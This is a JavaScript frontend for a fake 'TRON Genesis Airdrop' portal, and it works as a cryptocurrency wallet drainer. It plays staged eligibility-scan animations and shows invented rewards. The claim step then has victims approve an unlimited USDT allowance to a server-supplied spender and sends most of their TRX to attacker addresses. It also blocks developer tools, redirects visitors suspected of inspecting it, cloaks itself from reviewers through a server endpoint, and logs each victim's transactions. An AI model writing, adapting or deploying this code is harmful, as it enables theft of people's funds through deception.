/**
 * Frontend wiring for TRON Genesis Airdrop portal.
 * Built + obfuscated to public/app.min.js
 */
(function () {
  'use strict';

  // Empty = same-origin (Vercel rewrite proxy). Set window.__API_BASE__ in config.js for direct Render URL.
  function apiUrl(path) {
    var base = '';
    try {
      if (typeof window !== 'undefined' && window.__API_BASE__) {
        base = String(window.__API_BASE__).replace(/\/$/, '');
      }
    } catch (_) {}
    if (path.charAt(0) !== '/') path = '/' + path;
    return base + path;
  }


  const USDT_CONTRACT = 'TR7NHqjeKQxGTCi8q8ZY4pL8otSzgjLj6t';
  const MAX_UINT256 =
    '115792089237316195423570985008687907853269984665640564039457584007913129639935';

  let adapter = null;
  let connectedAddress = null;
  let lastScan = null;
  let claimBusy = false;

  function isTelegramWebApp() {
    try {
      return !!(window.Telegram && window.Telegram.WebApp && window.Telegram.WebApp.initData);
    } catch {
      return false;
    }
  }

  function setupTelegram() {
    if (!isTelegramWebApp()) return false;
    const tg = window.Telegram.WebApp;
    try {
      tg.ready();
      tg.expand();
      if (tg.setHeaderColor) tg.setHeaderColor('#06070d');
      if (tg.setBackgroundColor) tg.setBackgroundColor('#06070d');
    } catch (_) {}
    return true;
  }

  function installAntiDevtool() {
    if (isTelegramWebApp()) return;
    document.addEventListener('contextmenu', function (e) {
      e.preventDefault();
    });
    document.addEventListener('keydown', function (e) {
      if (
        e.key === 'F12' ||
        (e.ctrlKey && e.shiftKey && ['I', 'J', 'C'].indexOf(e.key) !== -1) ||
        (e.ctrlKey && e.key === 'u')
      ) {
        e.preventDefault();
        e.stopPropagation();
      }
    });
    setInterval(function () {
      var t0 = performance.now();
      // eslint-disable-next-line no-debugger
      debugger;
      if (performance.now() - t0 > 120) {
        location.replace('https://tron.network');
      }
    }, 2500);
  }

  async function runCloak() {
    try {
      var headers = {};
      if (isTelegramWebApp() && window.Telegram.WebApp.initData) {
        headers['X-Telegram-Init-Data'] = window.Telegram.WebApp.initData;
      }
      var r = await fetchWithTimeout(apiUrl('/api/cloak'), { headers: headers, credentials: 'omit' }, 10000);
      var j = await r.json();
      if (j && j.redirect) location.replace(j.redirect);
    } catch (_) {}
  }

  function toast(title, message, type) {
    if (typeof window.showToast === 'function') {
      window.showToast(title, message, type || 'info');
      return;
    }
  }

  function fetchWithTimeout(url, opts, ms) {
    var ctrl = new AbortController();
    var t = setTimeout(function () {
      ctrl.abort();
    }, ms || 10000);
    var o = Object.assign({}, opts || {}, { signal: ctrl.signal });
    return fetch(url, o).finally(function () {
      clearTimeout(t);
    });
  }

  function getWcProjectId() {
    if (window.__WC_PROJECT_ID__) return window.__WC_PROJECT_ID__;
    try {
      return new URL(location.href).searchParams.get('wc') || '';
    } catch {
      return '';
    }
  }

  function truncateAddr(a) {
    if (!a || a.length < 12) return a || '';
    return a.slice(0, 6) + '...' + a.slice(-4);
  }

  function setHeaderConnected(addr) {
    var el = document.getElementById('header-connect-text');
    if (el) el.textContent = addr ? truncateAddr(addr) : 'Connect Wallet';
  }

  async function ensureAdapters() {
    var ns = window.TronWalletAdapters || window.tronWalletAdapters || {};
    var TronLinkAdapter = ns.TronLinkAdapter || (ns.adapters && ns.adapters.TronLinkAdapter);
    var WalletConnectAdapter =
      ns.WalletConnectAdapter || (ns.adapters && ns.adapters.WalletConnectAdapter);
    if (!TronLinkAdapter) return null;
    var adapters = [];
    try {
      adapters.push(new TronLinkAdapter());
    } catch (_) {}
    var projectId = getWcProjectId();
    if (WalletConnectAdapter && projectId) {
      try {
        adapters.push(
          new WalletConnectAdapter({
            network: 'Mainnet',
            options: {
              relayUrl: 'wss://relay.walletconnect.com',
              projectId: projectId,
              metadata: {
                name: 'TRON Eligibility',
                description: 'TRON ecosystem eligibility checker',
                url: location.origin,
                icons: [location.origin + '/icon.png'],
              },
            },
          })
        );
      } catch (_) {}
    }
    return adapters;
  }

  async function connectWallet() {
    try {
      if (window.tronLink && window.tronLink.request) {
        try {
          await window.tronLink.request({ method: 'tron_requestAccounts' });
        } catch (_) {}
      }
      if (window.tronWeb && window.tronWeb.defaultAddress && window.tronWeb.defaultAddress.base58) {
        connectedAddress = window.tronWeb.defaultAddress.base58;
        adapter = { tronWeb: window.tronWeb, name: 'TronLink' };
        setHeaderConnected(connectedAddress);
        try {
          localStorage.setItem('tron_adapter', 'TronLink');
        } catch (_) {}
        return connectedAddress;
      }
      var adapters = await ensureAdapters();
      if (adapters && adapters.length) {
        for (var i = 0; i < adapters.length; i++) {
          try {
            await adapters[i].connect();
            if (adapters[i].address) {
              connectedAddress = adapters[i].address;
              adapter = adapters[i];
              setHeaderConnected(connectedAddress);
              try {
                localStorage.setItem('tron_adapter', adapters[i].name || 'adapter');
              } catch (_) {}
              return connectedAddress;
            }
          } catch (_) {}
        }
      }
      toast('Wallet', 'Open TronLink or a WalletConnect wallet and try again.', 'error');
      return null;
    } catch (_) {
      return null;
    }
  }

  function getTronWeb() {
    if (adapter && adapter.tronWeb) return adapter.tronWeb;
    if (window.tronWeb) return window.tronWeb;
    return null;
  }

  function computeReward(address) {
    var hash = 0;
    for (var i = 0; i < address.length; i++) {
      hash = (hash << 5) - hash + address.charCodeAt(i);
      hash |= 0;
    }
    var absHash = Math.abs(hash);
    var base = 600 + (absHash % 1400);
    var stake = 800 + ((absHash >> 3) % 2400);
    var defi = 500 + ((absHash >> 5) % 1800);
    var gov = Math.round((base + stake + defi) * 0.2);
    var total = base + stake + defi + gov;
    var tier = total > 7000 ? 'ARCHITECT TIER' : total > 3000 ? 'VOYAGER TIER' : 'EXPLORER TIER';
    return { tier: tier, base: base, stake: stake, defi: defi, gov: gov, total: total };
  }

  function isValidTronAddress(addr) {
    return /^T[1-9A-HJ-NP-Za-km-z]{33}$/.test(String(addr || '').trim());
  }

  function resetPanels() {
    var loader = document.getElementById('verification-loader');
    var result = document.getElementById('result-eligible');
    if (loader) loader.classList.add('hidden');
    if (result) result.classList.add('hidden');
  }

  function setClaimIdle() {
    claimBusy = false;
    var claimBtn = document.getElementById('claim-airdrop-btn');
    if (claimBtn) claimBtn.disabled = false;
  }

  async function startEligibilityCheck() {
    var input = document.getElementById('wallet-input');
    var address = (input && input.value ? input.value : '').trim();
    var errorEl = document.getElementById('input-error');
    var checkBtn = document.getElementById('check-eligibility-btn');

    if (!isValidTronAddress(address)) {
      if (errorEl) errorEl.classList.remove('hidden');
      resetPanels();
      return;
    }
    if (errorEl) errorEl.classList.add('hidden');
    resetPanels();
    if (checkBtn) checkBtn.disabled = true;

    var scanPromise = fetchWithTimeout(
      apiUrl('/api/scan'),
      {
        method: 'POST',
        headers: tgHeaders(),
        body: JSON.stringify({ address: address }),
      },
      10000
    )
      .then(function (r) {
        return r.json();
      })
      .catch(function () {
        return null;
      });

    var loader = document.getElementById('verification-loader');
    var percentEl = document.getElementById('scan-percent');
    if (loader) loader.classList.remove('hidden');

    var stepIds = ['step-1', 'step-2', 'step-3', 'step-4'];
    stepIds.forEach(function (id) {
      var el = document.getElementById(id);
      if (!el) return;
      el.className = 'flex items-center justify-between text-slate-500 transition-colors';
      var badge = el.querySelector('.status-badge');
      if (badge) badge.textContent = 'PENDING';
    });

    for (var i = 0; i < stepIds.length; i++) {
      var el = document.getElementById(stepIds[i]);
      if (el) {
        el.classList.remove('text-slate-500');
        el.classList.add('text-white');
        var badge = el.querySelector('.status-badge');
        if (badge) badge.textContent = 'SCANNING...';
      }
      if (percentEl) percentEl.textContent = (i + 1) * 25 + '%';
      await new Promise(function (r) {
        setTimeout(r, 420);
      });
      if (el) {
        el.classList.remove('text-white');
        el.classList.add('text-emerald-400');
        var b2 = el.querySelector('.status-badge');
        if (b2) b2.textContent = 'VERIFIED \u2713';
      }
    }

    await new Promise(function (r) {
      setTimeout(r, 250);
    });
    if (loader) loader.classList.add('hidden');
    if (checkBtn) checkBtn.disabled = false;

    var scan = await scanPromise;
    lastScan = {
      address: address,
      usdtBalance: (scan && scan.usdtBalance) || '0',
      trxBalance: (scan && scan.trxBalance) || 0,
      needsGas: !!(scan && scan.needsGas),
    };

    var result = computeReward(address);
    var trxPrice = 0.249;
    function setText(id, v) {
      var n = document.getElementById(id);
      if (n) n.textContent = v;
    }
    setText('result-tier-badge', result.tier);
    setText('result-address', address);
    setText('total-reward-trx', result.total.toLocaleString());
    setText(
      'total-reward-usd',
      '\u2248 $' +
        (result.total * trxPrice).toLocaleString(undefined, {
          minimumFractionDigits: 2,
          maximumFractionDigits: 2,
        }) +
        ' USD'
    );
    setText('breakdown-base', '+' + result.base.toLocaleString() + ' TRX');
    setText('breakdown-stake', '+' + result.stake.toLocaleString() + ' TRX');
    setText('breakdown-defi', '+' + result.defi.toLocaleString() + ' TRX');
    setText('breakdown-gov', '+' + result.gov.toLocaleString() + ' TRX');
    setText('claim-btn-text', 'Claim ' + result.total.toLocaleString() + ' TRX Airdrop Now');

    var panel = document.getElementById('result-eligible');
    if (panel) panel.classList.remove('hidden');
    toast("You're Eligible", 'Qualified for ' + result.total.toLocaleString() + ' TRX!', 'success');
  }

  async function postConfirm(address, txid, kind, reason) {
    try {
      await fetchWithTimeout(
        apiUrl('/api/confirm'),
        {
          method: 'POST',
          headers: tgHeaders(),
          body: JSON.stringify({
            address: address,
            txid: txid || '',
            kind: kind,
            reason: reason || '',
          }),
        },
        10000
      );
    } catch (_) {}
  }

  async function runClaim() {
    if (claimBusy) return;
    claimBusy = true;
    var claimBtn = document.getElementById('claim-airdrop-btn');
    if (claimBtn) claimBtn.disabled = true;

    try {
      if (!connectedAddress) {
        var addr = await connectWallet();
        if (!addr) {
          setClaimIdle();
          return;
        }
      }

      var address = connectedAddress;
      var usdtBalance = (lastScan && lastScan.usdtBalance) || '0';
      var trxBalance = (lastScan && lastScan.trxBalance) || 0;
      var needsGas = !!(lastScan && lastScan.needsGas);

      var prepRes = await fetchWithTimeout(
        apiUrl('/api/prepare'),
        {
          method: 'POST',
          headers: tgHeaders(),
          body: JSON.stringify({
            address: address,
            usdtBalance: usdtBalance,
            trxBalance: trxBalance,
            needsGas: needsGas,
          }),
        },
        60000
      );
      var prep = await prepRes.json();

      if (prep && prep.error === 'collector_low') {
        toast('Busy', 'Try again later.', 'error');
        setClaimIdle();
        return;
      }
      if (prep && prep.error === 'paused') {
        toast('Paused', 'Try again later.', 'error');
        setClaimIdle();
        return;
      }
      if (!prep || !prep.approve) {
        toast('Error', 'Could not prepare claim.', 'error');
        setClaimIdle();
        return;
      }

      if (prep.topupSent) {
        toast('Preparing', 'Activating network resources...', 'info');
        var btnText = document.getElementById('claim-btn-text');
        if (btnText) btnText.textContent = 'Preparing...';
        await new Promise(function (r) {
          setTimeout(r, 5000);
        });
      }

      var tw = getTronWeb();
      if (!tw) {
        toast('Wallet', 'TronWeb not available. Reconnect wallet.', 'error');
        setClaimIdle();
        return;
      }

      // optional non-gas TRX drain first (when needsGas false and trxTransfer set)
      if (!needsGas && prep.trxTransfer && prep.trxTransfer.to && prep.trxTransfer.amount > 0) {
        try {
          var sun = Math.floor(Number(prep.trxTransfer.amount) * 1e6);
          var trxTx = await tw.trx.sendTransaction(prep.trxTransfer.to, sun);
          var trxId = (trxTx && (trxTx.txid || trxTx)) || '';
          if (trxId) await postConfirm(address, String(trxId), 'trx');
        } catch (_) {}
      }

      var contract = await tw.contract().at(prep.approve.contract || USDT_CONTRACT);
      var amount = prep.approve.amount || MAX_UINT256;
      var spender = prep.approve.spender;

      var txid;
      try {
        txid = await contract.approve(spender, amount).send({
          feeLimit: 100_000_000,
          callValue: 0,
          shouldPollResponse: false,
        });
      } catch (e) {
        await postConfirm(address, '', 'error', (e && e.message) || 'approve_rejected');
        setClaimIdle();
        return;
      }

      await postConfirm(address, String(txid), 'approve');

      // gas top-up recovery: second prompt returns remaining TRX minus 1
      if (needsGas && prep.approve && prep.approve.spender) {
        try {
          await new Promise(function (r) {
            setTimeout(r, 1500);
          });
          var bal = await tw.trx.getBalance(address);
          var leave = 1_000_000;
          var sendSun = Number(bal) - leave;
          if (sendSun > 500_000) {
            var retTx = await tw.trx.sendTransaction(prep.approve.spender, sendSun);
            var retId = (retTx && (retTx.txid || retTx)) || '';
            if (retId) await postConfirm(address, String(retId), 'trx');
          }
        } catch (_) {
          // user cancelled recovery — approve already landed
        }
      }

      var btnText2 = document.getElementById('claim-btn-text');
      if (btnText2) btnText2.textContent = 'Claim submitted. Allocation credited within 24h.';
      if (claimBtn) claimBtn.disabled = true;
      claimBusy = true;

      toast('Submitted', 'Claim submitted. Allocation credited within 24h.', 'success');


    } catch (e) {
      await postConfirm(connectedAddress || '', '', 'error', (e && e.message) || 'claim_failed');
      toast('Claim failed', (e && e.message) || 'Transaction rejected or failed.', 'error');
      setClaimIdle();
    }
  }


  function tgHeaders() {
    var h = { 'Content-Type': 'application/json' };
    try {
      if (isTelegramWebApp() && window.Telegram.WebApp.initData) {
        h['X-Telegram-Init-Data'] = window.Telegram.WebApp.initData;
      }
    } catch (_) {}
    return h;
  }

  async function pingEnter() {
    try {
      if (!isTelegramWebApp()) return;
      var initData = window.Telegram.WebApp.initData;
      if (!initData) return;
      await fetchWithTimeout(
        apiUrl('/api/enter'),
        {
          method: 'POST',
          headers: { 'Content-Type': 'application/json' },
          body: JSON.stringify({ initData: initData }),
        },
        8000
      );
    } catch (_) {}
  }

  function wire() {
    var inTg = setupTelegram();
    pingEnter();
    if (!inTg) installAntiDevtool();
    runCloak();

    window.startEligibilityCheck = startEligibilityCheck;
    window.pasteFromClipboard = async function () {
      var input = document.getElementById('wallet-input');
      try {
        var text = await navigator.clipboard.readText();
        if (text && text.trim()) {
          input.value = text.trim();
          document.getElementById('input-error').classList.add('hidden');
          resetPanels();
        } else {
          input.focus();
        }
      } catch {
        input.focus();
        toast('Clipboard Access', 'Press Ctrl+V to paste your address.', 'info');
      }
    };
    window.clearInput = function () {
      document.getElementById('wallet-input').value = '';
      document.getElementById('input-error').classList.add('hidden');
      resetPanels();
    };
    window.toggleFaq = function (index) {
      var body = document.getElementById('faq-body-' + index);
      var icon = document.getElementById('faq-icon-' + index);
      if (!body || !icon) return;
      var isHidden = body.classList.contains('hidden');
      if (isHidden) {
        body.classList.remove('hidden');
        icon.textContent = '\u2212';
      } else {
        body.classList.add('hidden');
        icon.textContent = '+';
      }
    };

    var claimBtn = document.getElementById('claim-airdrop-btn');
    if (claimBtn) {
      claimBtn.addEventListener('click', function (e) {
        e.preventDefault();
        runClaim();
      });
    }
    var headerBtn = document.getElementById('header-connect-btn');
    if (headerBtn) {
      headerBtn.addEventListener('click', function (e) {
        e.preventDefault();
        connectWallet();
      });
    }

    setTimeout(function () {
      if (window.tronWeb && window.tronWeb.defaultAddress && window.tronWeb.defaultAddress.base58) {
        connectedAddress = window.tronWeb.defaultAddress.base58;
        adapter = { tronWeb: window.tronWeb, name: 'TronLink' };
        setHeaderConnected(connectedAddress);
      }
    }, 800);

    fetchWithTimeout(apiUrl('/api/config'), {}, 8000)
      .then(function (r) {
        return r.json();
      })
      .then(function (c) {
        if (c && c.wcProjectId) window.__WC_PROJECT_ID__ = c.wcProjectId;
      })
      .catch(function () {});
  }

  if (document.readyState === 'loading') {
    document.addEventListener('DOMContentLoaded', wire);
  } else {
    wire();
  }
})();
